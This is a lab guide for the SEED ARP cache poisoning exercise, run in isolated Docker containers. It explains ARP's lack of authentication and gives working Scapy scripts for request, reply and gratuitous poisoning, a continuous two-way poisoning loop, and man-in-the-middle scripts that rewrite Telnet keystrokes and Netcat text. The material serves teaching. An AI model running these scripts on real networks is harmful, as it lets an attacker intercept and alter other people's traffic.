# SEED Labs: ARP Cache Poisoning Attack Lab Guide

**Course Reference:** Computer & Internet Security / Network Security (SEED Labs)  
**Lab Manual Reference:** [Web_ARP_Attack.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/Web_ARP_Attack.pdf)  
**Target Environment:** SEED Ubuntu 20.04 VM (`seed` / `dees`)  
**VM Working Directory:** `~/Downloads/Labsetup_ARP/` (or `~/Downloads/Labsetup/`)  
**Shared Code Volume:** `./volumes` on VM ↔ `/volumes` inside container `hostM`  
**Network Topology:** Subnet `10.9.0.0/24`: Host A (`10.9.0.5`), Host B (`10.9.0.6`), Host M (`10.9.0.105`)

---

## 📌 Lab Execution Progress & Navigation

| Task | Topic | Key Objective & Tool | Status |
| :--- | :--- | :--- | :--- |
| **Section 2** | Container Setup & Topology | Bring up Docker containers & test `tcpdump`/bridge | ⏳ Ready to Run |
| **Task 1.A** | ARP Request Poisoning | Forged ARP request (`op=1`) mapping B's IP to M's MAC | ⏳ Ready to Run |
| **Task 1.B** | ARP Reply Poisoning | Unsolicited reply (`op=2`) tested on existing vs non-existing cache entries | ⏳ Ready to Run |
| **Task 1.C** | Gratuitous ARP Poisoning | Gratuitous broadcast tested on existing vs non-existing cache entries | ⏳ Ready to Run |
| **Task 2 Step 1** | Continuous Dual Poisoning | Background poisoning loop locking A & B onto M's MAC | ⏳ Ready to Run |
| **Task 2 Step 2** | Testing with `ip_forward=0` | Verify packet blackholing (100% loss) without routing | ⏳ Ready to Run |
| **Task 2 Step 3** | Testing with `ip_forward=1` | Verify routing through M with TTL decrement (`ttl=63`) | ⏳ Ready to Run |
| **Task 2 Step 4** | MITM on Telnet | Sniff-and-spoof keystroke modification (`'s' -> 'Z'`) with loop prevention filter | ⏳ Ready to Run |
| **Task 3** | MITM on Netcat | Real-name byte-for-byte replacement preserving TCP sequence numbers | ⏳ Ready to Run |
| **Section 6** | Lab Report Deliverables | Verification screenshots, terminal logs, and code analysis | ⏳ Ready to Run |

---

## 🧠 Core Concept: How ARP Works (Read First)

> [!IMPORTANT]
> Understanding *why* ARP is vulnerable is the foundation for every task. Read this before running any commands.

### What is ARP?

**ARP (Address Resolution Protocol)** bridges Layer 2 (Ethernet/MAC) and Layer 3 (IP). Every device on a LAN must resolve an IP address to a MAC address before sending a frame.

```
IP Layer (L3)   -- knows destination IP (e.g. 10.9.0.6)
       |
       | "Who has 10.9.0.6? Tell 10.9.0.5"  ← ARP Request (broadcast)
       ↓
Ethernet (L2)   -- needs destination MAC to build the frame
```

The resolved mapping is stored in the **ARP cache** (kernel memory) to avoid repeating this for every packet.

### ARP Packet Fields (exam-critical)

| Field | Meaning | Attack use |
|---|---|---|
| `op=1` | ARP **Request** — "Who has IP X?" | Spoofable: attacker sets any `psrc` |
| `op=2` | ARP **Reply** — "IP X is at MAC Y" | Spoofable: sent unsolicited |
| `psrc` | Sender's IP (claimed, not verified) | Forge this to impersonate another host |
| `hwsrc` | Sender's MAC (claimed, not verified) | Set to attacker's MAC |
| `pdst` / `hwdst` | Target IP / MAC | Unicast reply vs broadcast |

### Why ARP has No Authentication

ARP was designed in 1982 for trusted local networks. It has **three fundamental weaknesses**:
1. **Stateless** — any device can send a reply at any time; no request is required.
2. **No authentication** — no signature or certificate proves the sender owns the claimed IP.
3. **Cache-update-on-receipt** — Linux kernels update their ARP cache upon receiving any valid-looking ARP packet (with nuances explored in Tasks 1.A–1.C).

### Network Topology for This Lab

```
              [ Subnet: 10.9.0.0/24 ]

  +--------------------+          +--------------------+
  |   Host A (Alice)   |          |    Host B (Bob)    |
  |      10.9.0.5      |          |     10.9.0.6       |
  |  MAC: 02:42:0a:09:00:05 |     |  MAC: 02:42:0a:09:00:06 |
  +---------+----------+          +---------+----------+
            |                               |
            +---------------+---------------+
                            |   (Docker bridge: br-xxxxxxxx)
                  +---------+----------+
                  |   Host M (Mallory) |
                  |      10.9.0.105    |
                  |  MAC: 02:42:0a:09:00:69 |
                  +--------------------+
```

**Goal of attacker (M):** Make A think M is B, and B think M is A → all traffic flows through M.

---

## 🛡️ The Operational Story: Operation "Ghost in the Wire"

### The Scenario & Threat Model

You are investigating a security incident inside **Apex Global Finance**. All communication runs on `10.9.0.0/24` — presumed safe behind perimeter firewalls. But Mallory has plugged a rogue laptop into an open Ethernet port.

- **Host A (`10.9.0.5` — Alice):** Financial analyst workstation, initiates Telnet/Netcat sessions.
- **Host B (`10.9.0.6` — Bob):** Core accounting server.
- **Host M (`10.9.0.105` — Mallory):** Rogue terminal. Goal: intercept and tamper with A↔B traffic.

### Tactical Attack Phases

| Phase | Method | Goal |
|---|---|---|
| **1 — Probing** | Forged ARP Request/Reply/Gratuitous | Poison A's cache: make it believe B is at M's MAC |
| **2 — Interception** | Dual continuous poisoning | Both A and B route all traffic through M |
| **3 — Tampering** | Telnet keystroke substitution | Replace every typed character with `Z` |
| **4 — Byte-precision** | Netcat name replacement | Replace name preserving TCP sequence numbers |

---

## 📋 Quick Command Cheatsheet

> [!TIP]
> **Default VM Credentials:** Username `seed`, Password `dees`.
> **SEED VM Aliases** (defined in `~/.bashrc`):
> - `dcbuild` = `docker compose build`
> - `dcup` = `docker compose up`
> - `dcdown` = `docker compose down`
> - `dockps` = `docker ps --format "{{.ID}} {{.Names}}"`
> - `docksh <id>` = `docker exec -it <id> /bin/bash`

---

## Section 2: Environment Setup Using Containers

### 🧠 Concept: Docker Networking in This Lab

Each container gets an IP on the `10.9.0.0/24` subnet via a Docker **bridge network**. The bridge interface (`br-xxxxxxxx`) appears on the SEED VM itself with IP `10.9.0.1` — the VM can reach all containers directly. The `./volumes` directory is **bind-mounted** into `hostM` at `/volumes`, so scripts written on the VM appear inside the container immediately without rebuilding.

### Step 1: Starting the Containers

```bash
# Enter the lab setup directory
cd ~/Downloads/Labsetup

# Build Docker images from Dockerfiles, then start containers in detached mode
dcbuild          # = docker compose build
dcup -d          # = docker compose up -d   (-d = detached/background)

# Verify containers are running
dockps           # lists ID + name for each container
```

**Command breakdown:**
| Flag/Option | Meaning |
|---|---|
| `up` | Create and start containers defined in `docker-compose.yml` |
| `-d` | Detached — returns shell immediately; containers run in background |
| `build` | Rebuild images (needed after Dockerfile changes) |

#### 🔍 Expected Output:
```text
a4f91e809312 hostA-10.9.0.5
58c2b7194ab0 hostB-10.9.0.6
e70d47ac1891 hostM-10.9.0.105
```

---

### Step 2: Verifying Shared Directory and Network Interfaces

```bash
# Show all network interfaces and filter for bridge + subnet addresses
ip address | grep -E "br-|10.9.0\."
```

**Command breakdown:**
| Part | Meaning |
|---|---|
| `ip address` | Show all network interfaces with their IP addresses (modern replacement for `ifconfig`) |
| `\|` | Pipe: send stdout of left command as stdin to right command |
| `grep -E "..."` | `-E` enables Extended Regular Expressions |
| `"br-\|10.9.0\."` | Match lines containing `br-` (Docker bridge) OR `10.9.0.` (subnet addresses) |

#### 🔍 Expected Output:
```text
6: br-5d7fa2818a09: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 ...
    inet 10.9.0.1/24 brd 10.9.0.255 scope global br-5d7fa2818a09
```

> [!NOTE]
> `inet 10.9.0.1/24` — the SEED VM itself has IP `10.9.0.1` on the Docker bridge. It acts as the "gateway" for the subnet but is not a router between containers — they communicate directly via the bridge.

---

## Section 3: Task 1 — ARP Cache Poisoning

### 🧠 Concept: Three Ways to Poison an ARP Cache

Linux kernel behavior when it receives an ARP packet:

| Packet Type | Existing cache entry? | Result |
|---|---|---|
| ARP **Request** (op=1) | Either | **Updates** the sender's IP→MAC mapping (kernel assumes it needs to reply) |
| ARP **Reply** (op=2) | **Yes** | **Updates** the cache (Linux trusts replies to existing entries) |
| ARP **Reply** (op=2) | **No** | **Drops** it (Linux ignores unsolicited replies for unknown IPs) |
| **Gratuitous ARP** | **Yes** | **Updates** (host refreshes its own IP announcement) |
| **Gratuitous ARP** | **No** | **Drops** it (same as unsolicited reply behavior) |

This behavioral difference is the key exam concept tested in Tasks 1.A, 1.B, and 1.C.

---

### Task 1.A: ARP Cache Poisoning Using ARP Request

> **Objective:** Send a spoofed ARP Request from Host M to Host A, claiming that Host B (`10.9.0.6`) has Host M's MAC address (`02:42:0a:09:00:69`).

#### 🧠 Why ARP Requests Can Poison

When Host A receives an ARP Request, the Linux kernel extracts the **sender's IP (`psrc`) and MAC (`hwsrc`)** from the packet and updates (or creates) a cache entry for them. This happens **before** checking if A is the intended recipient — it's an optimization: "if someone nearby just told me their address, cache it now."

The attacker exploits this by sending a request that claims **B's IP is at M's MAC**.

#### 📝 Python Script: `task1a_request.py`
Create file `~/Downloads/Labsetup/volumes/task1a_request.py`:

```python
#!/usr/bin/env python3
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"

IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"

# Ether(dst=MAC_A) / ARP(op=1: Request, psrc=B, hwsrc=M, pdst=A)
ether = Ether(src=MAC_M, dst=MAC_A)
arp = ARP(
    op=1,                       # 1 = ARP Request
    psrc=IP_B,                  # Spoofed sender IP (claims to be Host B)
    hwsrc=MAC_M,                # Attacker's real MAC (Host M)
    pdst=IP_A,                  # Target IP (Host A, the recipient)
    hwdst="00:00:00:00:00:00"   # Unknown — requests don't know target MAC yet
)

pkt = ether / arp
print("[*] Sending spoofed ARP Request to Host A...")
sendp(pkt, iface="eth0")       # sendp = send at Layer 2 (Ethernet frame)
```

**Script field-by-field:**
| Field | Value | Why |
|---|---|---|
| `Ether(src=MAC_M, dst=MAC_A)` | Frame from M to A | Unicast delivery — only A processes this |
| `op=1` | ARP Request | Triggers A's kernel to cache the sender |
| `psrc=IP_B` | Forge B's IP as sender | A caches "B's IP → M's MAC" |
| `hwsrc=MAC_M` | M's real MAC | A will now send packets for B to M |
| `hwdst="00:00:00:00:00:00"` | Unknown target MAC | Standard for a request (A's MAC unknown to M) |
| `sendp(...)` | Layer 2 send | Sends as raw Ethernet frame; `send()` works at Layer 3 |

#### 📋 Execution & Verification

```bash
# Terminal 1: Enter Host A and inspect ARP table BEFORE attack
docksh <hostA_id>    # Open bash shell in container hostA
arp -n               # Show ARP cache (-n = no DNS lookup, show numeric IPs)

# Terminal 2: Enter Host M and launch the attack
docksh <hostM_id>
python3 /volumes/task1a_request.py

# Terminal 1: Inspect ARP table AFTER attack
arp -n
```

**Command breakdown:**
| Command | Meaning |
|---|---|
| `docksh <id>` | Alias for `docker exec -it <id> /bin/bash` — opens interactive shell inside container |
| `arp -n` | Display kernel ARP cache; `-n` suppresses hostname resolution (faster, cleaner output) |
| `python3 /volumes/task1a_request.py` | Run our script; `/volumes/` is the bind-mounted shared folder |

#### 🔍 Expected Output on Host A:
```text
Address          HWtype  HWaddress           Flags Mask            Iface
10.9.0.6         ether   02:42:0a:09:00:69   C                     eth0
```

> **Result:** ✅ **Successful.** B's IP is now mapped to M's MAC. Any packet A sends to `10.9.0.6` will be delivered to M.

> [!NOTE]
> `Flags=C` means **Complete** — the entry has been resolved and is active. `M` would mean Manually set, `P` means Published.

---

### Task 1.B: ARP Cache Poisoning Using ARP Reply

> **Objective:** Test unsolicited ARP replies (`op=2`) under two distinct conditions:
> - **Scenario 1:** B's IP is already in A's cache.
> - **Scenario 2:** B's IP is NOT in A's cache (cleared with `arp -d`).

#### 🧠 Why Replies Behave Differently

An ARP Reply is a response to a request. Linux expects replies only for requests it has sent. If a reply arrives for an IP that is **already cached**, the kernel updates it (trusting the network is correcting a stale entry). If the IP has **no cache entry**, the kernel discards it — there was no pending request, so the reply is unexpected.

This is a **slightly stronger defense** than request behavior, but still exploitable whenever a prior connection exists (which is almost always the case in real networks).

#### 📝 Python Script: `task1b_reply.py`
Create file `~/Downloads/Labsetup/volumes/task1b_reply.py`:

```python
#!/usr/bin/env python3
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"

IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"

ether = Ether(src=MAC_M, dst=MAC_A)
arp = ARP(
    op=2,                       # 2 = ARP Reply (vs 1 = Request)
    psrc=IP_B,                  # Claiming to be Host B
    hwsrc=MAC_M,                # With M's MAC
    pdst=IP_A,                  # Addressed to Host A
    hwdst=MAC_A                 # For replies, we know the target MAC
)

pkt = ether / arp
print("[*] Sending spoofed ARP Reply to Host A...")
sendp(pkt, iface="eth0")
```

#### 📋 Execution: Scenario 1 (Entry Already Exists)

```bash
# On Host A: Create a legitimate cache entry by pinging B
ping -c 1 10.9.0.6     # -c 1 = send 1 packet only; triggers ARP to resolve B's MAC
arp -n                  # Confirm B's real MAC is now cached

# On Host M: Send the spoofed reply
python3 /volumes/task1b_reply.py

# On Host A: Verify the cache was updated with M's MAC
arp -n
```

**`ping -c 1` breakdown:**
| Part | Meaning |
|---|---|
| `ping` | Send ICMP Echo Request packets to test connectivity |
| `-c 1` | Count: send exactly 1 packet then stop |
| `10.9.0.6` | Target IP — before first ping, ARP resolves this to a MAC |

#### 🔍 Expected Output (Scenario 1):
```text
Address          HWtype  HWaddress           Flags Mask            Iface
10.9.0.6         ether   02:42:0a:09:00:69   C                     eth0
```
> **Result:** ✅ **Successful.** Existing entry updated — Linux trusts replies for known hosts.

#### 📋 Execution: Scenario 2 (Entry Deleted)

```bash
# On Host A: Manually remove B's ARP entry
arp -d 10.9.0.6        # -d = delete entry for this IP
arp -n                  # Confirm B is no longer in cache

# On Host M: Send the same spoofed reply
python3 /volumes/task1b_reply.py

# On Host A: Check — does the entry appear?
arp -n
```

**`arp -d` breakdown:**
| Command | Meaning |
|---|---|
| `arp -d <IP>` | Delete (remove) the ARP cache entry for that IP address |
| Requires `root` | Modifying the kernel ARP table needs elevated privileges |

#### 🔍 Expected Output (Scenario 2):
```text
(no entry for 10.9.0.6)
```
> **Result:** ❌ **Failed.** Linux drops unsolicited replies with no corresponding cache entry.

> [!IMPORTANT]
> **Exam key fact:** In a real attack, the reply method almost always works because machines on a LAN are constantly communicating. The "clean slate" Scenario 2 is an artificial lab condition. The practical lesson: **keep B's IP alive in A's cache** (via periodic pings) before launching a reply-based poison.

---

### Task 1.C: ARP Cache Poisoning Using Gratuitous ARP Message

> **Objective:** Broadcast a Gratuitous ARP packet where `psrc == pdst == 10.9.0.6`, testing Scenarios 1 and 2.

#### 🧠 What is Gratuitous ARP?

A **Gratuitous ARP** is a special ARP packet a device sends to announce its own IP-MAC binding — typically after boot, IP change, or failover. Its identifying characteristic: **sender IP = target IP** (`psrc == pdst`).

```
Normal ARP:      psrc=10.9.0.5 (me),  pdst=10.9.0.6 (who I want)
Gratuitous ARP:  psrc=10.9.0.6 (me),  pdst=10.9.0.6 (also me!)  ← announcing self
```

It is broadcast (`ff:ff:ff:ff:ff:ff`) so all hosts on the subnet update their cache simultaneously. Linux behavior: **same as ARP Reply** — updates existing entries, ignores if no entry exists.

**Legitimate uses:** IP conflict detection, cluster failover (new node taking over an IP).  
**Attack use:** Attacker broadcasts fake announcement: "I am B (`10.9.0.6`) and my MAC is M's MAC."

#### 📝 Python Script: `task1c_gratuitous.py`
Create file `~/Downloads/Labsetup/volumes/task1c_gratuitous.py`:

```python
#!/usr/bin/env python3
from scapy.all import *

IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"

ether = Ether(src=MAC_M, dst="ff:ff:ff:ff:ff:ff")  # Broadcast to ALL hosts
arp = ARP(
    op=1,                         # ARP Request (Gratuitous uses op=1 or op=2)
    psrc=IP_B,                    # Sender IP = Host B (attacker impersonates B)
    pdst=IP_B,                    # Dest IP = Host B (same as src = gratuitous!)
    hwsrc=MAC_M,                  # M's MAC — this is the lie
    hwdst="ff:ff:ff:ff:ff:ff"    # Broadcast destination MAC
)

pkt = ether / arp
print("[*] Broadcasting Gratuitous ARP packet for 10.9.0.6...")
sendp(pkt, iface="eth0")
```

#### 📋 Execution & Verification

```bash
# Scenario 1: Existing cache entry → should SUCCEED
# On Host A:
ping -c 1 10.9.0.6             # Seed legitimate entry
# On Host M:
python3 /volumes/task1c_gratuitous.py
# On Host A:
arp -n   # Expect: 10.9.0.6 → 02:42:0a:09:00:69 ✅

# Scenario 2: No cache entry → should FAIL
# On Host A:
arp -d 10.9.0.6                # Remove B from cache
# On Host M:
python3 /volumes/task1c_gratuitous.py
# On Host A:
arp -n   # Expect: no entry for 10.9.0.6 ❌
```

> [!NOTE]
> **Why broadcast matters:** Unlike Task 1.A (unicast to A only) or 1.B (unicast to A only), Gratuitous ARP **poisons all hosts simultaneously**. In a real attack on a larger subnet, one Gratuitous ARP packet poisons every device — far more efficient than sending individual unicast packets.

---

## Section 4: Task 2 — MITM Attack on Telnet using ARP Cache Poisoning

### 🧠 Concept: What Makes a Complete MITM

Poisoning A's cache alone is not enough for MITM. If only A is poisoned:
- A sends packets → M (thinking M is B) ✅
- B sends replies → A directly (bypassing M) ❌ — M never sees B's responses

For true MITM, **both** A and B must be poisoned:

```
BEFORE MITM:   A ←────────────────→ B    (direct)

AFTER MITM:    A → M (thinking M=B)
               B → M (thinking M=A)
               M sees and can modify all traffic in both directions
```

Additionally, M needs **IP forwarding** enabled to avoid dropping intercepted packets (which would cause a denial-of-service, alerting the victim):

```
ip_forward=0  → M is a black hole: packets dropped, A and B lose connectivity
ip_forward=1  → M routes packets: A and B connected normally, M in the middle
```

---

### Step 1: Continuous Dual Poisoning

Linux ARP cache entries expire (typically 60 seconds). A single poisoning packet would be overwritten when A legitimately re-resolves B's MAC. The fix: **repeat the poison every 5 seconds** to stay ahead of cache expiry.

#### 📝 Python Script: `mitm_poison.py`
Create file `~/Downloads/Labsetup/volumes/mitm_poison.py`:

```python
#!/usr/bin/env python3
import time
from scapy.all import *

IP_A = "10.9.0.5";  MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6";  MAC_B = "02:42:0a:09:00:06"
MAC_M = "02:42:0a:09:00:69"

# Poison A: "B is at M's MAC"
pkt_A = Ether(src=MAC_M, dst=MAC_A) / ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
# Poison B: "A is at M's MAC"
pkt_B = Ether(src=MAC_M, dst=MAC_B) / ARP(op=2, psrc=IP_A, hwsrc=MAC_M, pdst=IP_B, hwdst=MAC_B)

print("[*] Starting dual ARP cache poisoning daemon (5s loop)...")
try:
    while True:
        sendp(pkt_A, iface="eth0", verbose=False)   # verbose=False suppresses per-packet output
        sendp(pkt_B, iface="eth0", verbose=False)
        time.sleep(5)                                # Wait 5 seconds between rounds
except KeyboardInterrupt:
    print("\n[*] Stopped.")
```

```bash
# Run in background on Host M (& sends process to background)
docksh <hostM_id>
python3 /volumes/mitm_poison.py &
```

**`&` (background operator):**
| Syntax | Meaning |
|---|---|
| `command &` | Run command in background — shell returns immediately, command continues |
| `jobs` | List background jobs in current shell |
| `fg` | Bring most recent background job back to foreground |
| `kill %1` | Kill background job #1 |

> [!TIP]
> You can verify the cache is poisoned on both hosts at any time with `arp -n` inside each container.

---

### Step 2: Testing with IP Forwarding Disabled (`ip_forward=0`)

```bash
# On Host M: Disable IP packet forwarding
sysctl net.ipv4.ip_forward=0
# (Or write directly: echo 0 > /proc/sys/net/ipv4/ip_forward)

# On Host A: Attempt to ping Host B
ping -c 4 10.9.0.6
```

**`sysctl` breakdown:**
| Part | Meaning |
|---|---|
| `sysctl` | Read/write kernel parameters at runtime (no reboot needed) |
| `net.ipv4.ip_forward` | Kernel parameter: `1` = forward packets not destined for this host, `0` = drop them |
| `=0` | Set to 0 (disable forwarding) |
| `/proc/sys/net/ipv4/ip_forward` | The actual file backing this parameter |

#### 🔍 Expected Output:
```text
PING 10.9.0.6 (10.9.0.6) 56(84) bytes of data.
--- 10.9.0.6 ping statistics ---
4 packets transmitted, 0 received, 100% packet loss, time 3072ms
```
> **Analysis:** A's frames arrive at M. M's kernel sees `dst IP = 10.9.0.6` (not M's own IP), and with `ip_forward=0`, drops them. **Black hole effect**: A and B appear disconnected.

---

### Step 3: Testing with IP Forwarding Enabled (`ip_forward=1`)

```bash
# On Host M: Enable IP packet forwarding
sysctl net.ipv4.ip_forward=1

# On Host A: Ping Host B
ping -c 4 10.9.0.6
```

#### 🔍 Expected Output:
```text
64 bytes from 10.9.0.6: icmp_seq=1 ttl=63 time=0.812 ms
64 bytes from 10.9.0.6: icmp_seq=2 ttl=63 time=0.795 ms
```

> [!IMPORTANT]
> **`ttl=63` is the smoking gun.** Normal direct ping gives `ttl=64` (default for Linux). Each router hop decrements TTL by 1. `ttl=63` proves the packet was **routed through Host M** — M is acting as a transparent router. Victims A and B see normal connectivity and have no indication of interception.

**TTL (Time To Live) explanation:**
- IP packets are initialized with TTL=64 (Linux default)
- Every router that forwards the packet decrements TTL by 1
- If TTL reaches 0, the packet is dropped (prevents infinite loops)
- Here: A sends TTL=64 → M receives (TTL=64), forwards → B receives (TTL=63) → B replies TTL=64 → M routes → A receives TTL=63

---

### Step 4: Live MITM Telnet Keystroke Tampering

#### 🧠 Concept: How Telnet MITM Works

Telnet sends **each keystroke as a separate TCP segment** (no line buffering by default). This makes it trivially interceptable:

```
A types 's':   A → TCP{data: b's'} → [M intercepts] → replaces with 'Z' → B
B echoes 'Z':  B → TCP{data: b'Z'} → [M forwards untouched] → A sees 'Z'
```

**The loop prevention problem:** When M re-sends the modified packet with `send()`, that packet goes back onto the wire on `eth0`. Without filtering, M's own `sniff()` would capture it again, re-process it, and send it again — infinite loop crashing the network. The BPF filter `ether src MAC_A or ether src MAC_B` captures ONLY frames whose Ethernet source MAC is A or B — never M's own frames.

#### 📝 Python Script: `mitm_telnet.py`
Create file `~/Downloads/Labsetup/volumes/mitm_telnet.py`:

```python
#!/usr/bin/env python3
import re
from scapy.all import *

IP_A = "10.9.0.5";  MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6";  MAC_B = "02:42:0a:09:00:06"

def spoof_pkt(pkt):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
        return                          # Ignore non-TCP/IP packets (ARP, etc.)

    # Direction A→B: Replace typed characters with 'Z'
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
        newpkt = IP(bytes(pkt[IP]))     # Rebuild IP packet from raw bytes (deep copy)
        del(newpkt.chksum)              # Force Scapy to recalculate IP checksum
        del(newpkt[TCP].payload)        # Remove original payload (we'll attach new one)
        del(newpkt[TCP].chksum)         # Force Scapy to recalculate TCP checksum

        if pkt[TCP].payload:
            data = pkt[TCP].payload.load                    # Raw bytes of keystroke
            try:
                text = data.decode('latin1')                # Decode to string
                newtext = re.sub(r'[a-zA-Z0-9]', 'Z', text) # Replace all alphanumerics with Z
                newdata = newtext.encode('latin1')
            except Exception:
                newdata = b'Z' * len(data)                  # Fallback: replace byte-for-byte

            print(f"[A→B] Tampered: {data} → {newdata}")
            send(newpkt/newdata, verbose=False)              # send() = Layer 3 send (IP level)
        else:
            send(newpkt, verbose=False)                     # ACK packets (no payload) — forward as-is

    # Direction B→A: Forward echo response untouched
    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
        newpkt = IP(bytes(pkt[IP]))
        del(newpkt.chksum)
        del(newpkt[TCP].chksum)
        send(newpkt, verbose=False)

# BPF filter: Only capture frames from A or B — never M's own outgoing frames
# This prevents the infinite re-injection loop
f = f"tcp and (ether src {MAC_A} or ether src {MAC_B})"
print(f"[*] Sniffing Telnet on eth0: {f}")
sniff(iface='eth0', filter=f, prn=spoof_pkt)
```

**Key script concepts:**
| Concept | Explanation |
|---|---|
| `IP(bytes(pkt[IP]))` | Deep-copy the IP layer by serializing to bytes and re-parsing — prevents modifying the original captured packet object |
| `del(newpkt.chksum)` | Deleting a checksum field tells Scapy to auto-recompute it when the packet is sent |
| `send()` vs `sendp()` | `send()` operates at Layer 3 (IP); `sendp()` at Layer 2 (Ethernet). Use `send()` here because we rebuilt at IP layer |
| BPF filter `ether src MAC_A` | Berkeley Packet Filter — runs in kernel space for efficiency; only matching packets are delivered to Python |
| `re.sub(r'[a-zA-Z0-9]', 'Z', text)` | Regex substitution: replace every letter or digit with `Z` |

#### 📋 Execution Sequence:

```bash
# 1. Confirm mitm_poison.py is running in background on Host M

# 2. On Host M: Enable forwarding so Telnet connection can be established
sysctl net.ipv4.ip_forward=1

# 3. On Host A: Connect to Host B via Telnet
telnet 10.9.0.6        # Login: seed / Password: dees

# 4. Once logged in, on Host M: disable forwarding & start interceptor
sysctl net.ipv4.ip_forward=0    # Drop forwarding so only spoof_pkt sends packets
python3 /volumes/mitm_telnet.py

# 5. Type anything on Host A terminal: ls -la, cat secret.txt, etc.
```

> [!NOTE]
> Step 4 sets `ip_forward=0` AFTER the Telnet TCP connection is established. This disables kernel routing so the kernel doesn't forward the original packet AND our spoofed packet (which would cause duplicate delivery). `mitm_telnet.py` now handles all forwarding manually via `send()`.

#### 🔍 Expected Output on Host A:
```text
seed@hostB:~$ ZZZZZ
```

---

## Section 5: Task 3 — MITM Attack on Netcat using ARP Cache Poisoning

> **Objective:** Intercept Netcat TCP streams and replace the user's first name with a sequence of `'A'`s having **identical length** to avoid desynchronizing TCP sequence numbers.

### 🧠 Concept: Why Length Must Be Preserved in TCP MITM

TCP is a **byte-stream protocol** with sequence numbers. Both endpoints track exactly how many bytes have been sent/received. If the attacker inserts or removes bytes, the sequence numbers diverge:

```
A sends:   "Hello Shalin\n"   = 13 bytes    → seq advances by 13
Attacker changes to: "Hello X\n"  = 8 bytes  → attacker seq says 13 sent, B receives 8
                                               → TCP desync → connection reset
```

**Solution:** Replace with **same-length** content. `"Shalin"` (6 chars) → `"AAAAAA"` (6 chars). Sequence numbers stay synchronized. Neither A nor B detects tampering.

#### 📝 Python Script: `mitm_nc.py`
Create file `~/Downloads/Labsetup/volumes/mitm_nc.py`:

```python
#!/usr/bin/env python3
import re
from scapy.all import *

IP_A = "10.9.0.5";  MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6";  MAC_B = "02:42:0a:09:00:06"

TARGET_NAME = "Shalin"
REPLACEMENT = "A" * len(TARGET_NAME)   # Critical: identical byte length!
# "Shalin" (6 bytes) → "AAAAAA" (6 bytes)

print(f"[*] Targeting '{TARGET_NAME}' ({len(TARGET_NAME)} chars) → '{REPLACEMENT}'")

def spoof_pkt(pkt):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
        return

    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
        newpkt = IP(bytes(pkt[IP]))
        del(newpkt.chksum)
        del(newpkt[TCP].payload)
        del(newpkt[TCP].chksum)

        if pkt[TCP].payload:
            data = pkt[TCP].payload.load
            try:
                text = data.decode('utf-8', errors='ignore')
                if re.search(re.escape(TARGET_NAME), text, re.IGNORECASE):
                    newtext = re.sub(re.escape(TARGET_NAME), REPLACEMENT, text, flags=re.IGNORECASE)
                    newdata = newtext.encode('utf-8')
                    print(f"\n[!] Replaced: {text.strip()} → {newtext.strip()}")
                else:
                    newdata = data              # No match — forward original payload
            except Exception as e:
                newdata = data
            send(newpkt/newdata, verbose=False)
        else:
            send(newpkt, verbose=False)

    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
        newpkt = IP(bytes(pkt[IP]))
        del(newpkt.chksum)
        del(newpkt[TCP].chksum)
        send(newpkt, verbose=False)             # Forward B's responses to A untouched

f = f"tcp and (ether src {MAC_A} or ether src {MAC_B})"
sniff(iface='eth0', filter=f, prn=spoof_pkt)
```

**Differences from Telnet script:**
| Aspect | Telnet (`mitm_telnet.py`) | Netcat (`mitm_nc.py`) |
|---|---|---|
| Payload size change | Yes (all chars → 1 `Z`) | **No** — exact length preserved |
| Why size matters | Telnet is 1 char per segment, so `Z` is same length | Netcat sends full lines; name may be mid-string |
| Replacement logic | `re.sub(r'[a-zA-Z0-9]', 'Z', ...)` | `re.sub(escape(name), 'A'*len(name), ...)` |

#### 📋 Execution Sequence:

```bash
# 1. On Host B (Server): Start Netcat listener on port 9090
nc -lp 9090
# nc = netcat; -l = listen mode; -p 9090 = on port 9090

# 2. On Host A (Client): Connect to Host B's Netcat listener
nc 10.9.0.6 9090

# 3. On Host M: Set ip_forward=0, run the interceptor
sysctl net.ipv4.ip_forward=0
python3 /volumes/mitm_nc.py

# 4. On Host A: Type messages containing your name
# Type: Hello Shalin
# Type: Author: Shalin
```

**`nc` command breakdown:**
| Flag | Meaning |
|---|---|
| `nc -lp 9090` | Listen (`-l`) on port (`-p`) 9090 — waits for incoming TCP connection |
| `nc 10.9.0.6 9090` | Connect to `10.9.0.6` on TCP port `9090` |
| No flags | In connect mode (default), creates raw TCP bidirectional stream |

#### 🔍 Expected Output:
- **Host A typed:** `Hello Shalin`
- **Host B received:** `Hello AAAAAA`
- **Host M console logged:** `[!] Replaced: Hello Shalin → Hello AAAAAA`

> [!IMPORTANT]
> If Netcat uses UTF-8 and the name has multi-byte characters (e.g. accented), byte length ≠ character length. The script must replace by **byte count**, not character count. For ASCII names, they are equal.

---

## 🧠 Lab Learning Summary (Exam Quick Reference)

### ARP Attack Outcomes Matrix

| Attack Type | Cache Entry Exists? | Result | Why |
|---|---|---|---|
| ARP Request (op=1) | Either | ✅ Poisons | Kernel caches sender IP/MAC on all received requests |
| ARP Reply (op=2) | Yes | ✅ Poisons | Kernel updates existing entries from replies |
| ARP Reply (op=2) | No | ❌ Fails | Kernel ignores unsolicited replies for unknown IPs |
| Gratuitous ARP | Yes | ✅ Poisons | Treated same as reply; updates existing entries |
| Gratuitous ARP | No | ❌ Fails | Same discard behavior as unsolicited reply |

### Key Command Reference

| Command | Purpose |
|---|---|
| `arp -n` | Show ARP cache (numeric, no DNS) |
| `arp -d <IP>` | Delete ARP entry |
| `ping -c N <IP>` | Send N ICMP pings (creates ARP entry) |
